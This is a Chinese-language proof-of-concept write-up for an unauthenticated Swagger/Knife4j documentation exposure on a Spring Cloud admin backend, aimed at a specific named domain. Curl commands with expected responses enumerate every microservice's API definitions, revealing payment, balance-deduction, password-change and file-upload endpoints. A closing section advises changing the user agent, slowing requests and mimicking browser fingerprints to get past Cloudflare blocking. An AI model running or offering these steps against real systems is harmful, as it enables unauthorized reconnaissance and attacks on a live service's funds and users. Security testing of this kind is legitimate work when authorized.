## 漏洞本质
Spring Cloud 管理后台把 Knife4j(Swagger/springdoc) 接口文档暴露在公网且未加鉴权。攻击者从聚合入口 `/api/v3/api-docs/swagger-config` 一次性拿到全部微服务的 OpenAPI 文档地址，再逐个拉取即可获得完整接口清单，直接暴露资金（支付下单/余额冻结/扣款）、认证（sso/login）与文件上传等高危攻击面。

## 前置条件
- 无需任何凭据/Token/Cookie。
- 能访问目标域（本案例 Cloudflare 前置，curl 需 -sk 且域名解析到 CF）。

## 复现步骤（curl）
```bash
TARGET=officialadmin.adcs02.top

# 1. Knife4j 文档 UI 未鉴权可访问
curl -sk -o /dev/null -D - "https://$TARGET/api/doc.html" | head -20
# 判据：HTTP/2 200，body 约 1903B，含 webjars/css/chunk-*.css

# 2. 匿名获取全部微服务 OpenAPI 入口清单（核心聚合点）
curl -sk "https://$TARGET/api/v3/api-docs/swagger-config"
# 判据：200，urls=[ad-advertise-server, ad-payment-server, ad-system-server, ad-auth, ssp-advertiser-server]

# 3. 匿名拉取支付模块完整接口定义（资金类敏感面）
curl -sk "https://$TARGET/api/admin-api/payment/v3/api-docs"
# 判据：200 约 5084B，paths 含 /pay/createOrder,/pay/getRechargeOrderPage,/pay/notify,/pay/submitOrderScreenshot

# 4. 匿名拉取系统模块 55 接口，含余额冻结/扣款与文件上传
curl -sk "https://$TARGET/api/admin-api/system/v3/api-docs"
# 判据：200 约 62364B，55 paths 含 /userBalance/freeze,/userBalance/unfreeze,/userBalance/deductFromFrozen,/user/modifyPassword,/common/uploadFile

# 5. 认证模块指标接口零鉴权，泄露限流/校验统计
curl -sk "https://$TARGET/api/admin-api/auth/sso/metrics"
# 判据：200 {"code":0,"msg":"操作成功","data":{"totalValidations":273,"failedValidations":270,"rateLimitTriggers":227}}
```

## 判据
- swagger-config 返回 200 且 urls 非空，即可判定文档聚合入口未鉴权。
- 单个微服务 /v3/api-docs 返回 200 且 paths 含资金/认证/上传类接口，判定为高危信息泄露。
- /sso/metrics 返回 200 且含 totalValidations/rateLimitTriggers，判定指标接口亦零鉴权。

## 失败常见原因
1. 网关路由前缀不统一：不同微服务文档地址不一定都在 `/api/admin-api/{service}/v3/api-docs`，应以 swagger-config 返回的 urls[] 实际路径为准。
2. Cloudflare 拦截异常 UA 或高频请求，换 UA / 降速 / 保持正常浏览器指纹。
3. 部分微服务文档被单独关闭，urls 列表里有的才是可拉取活口。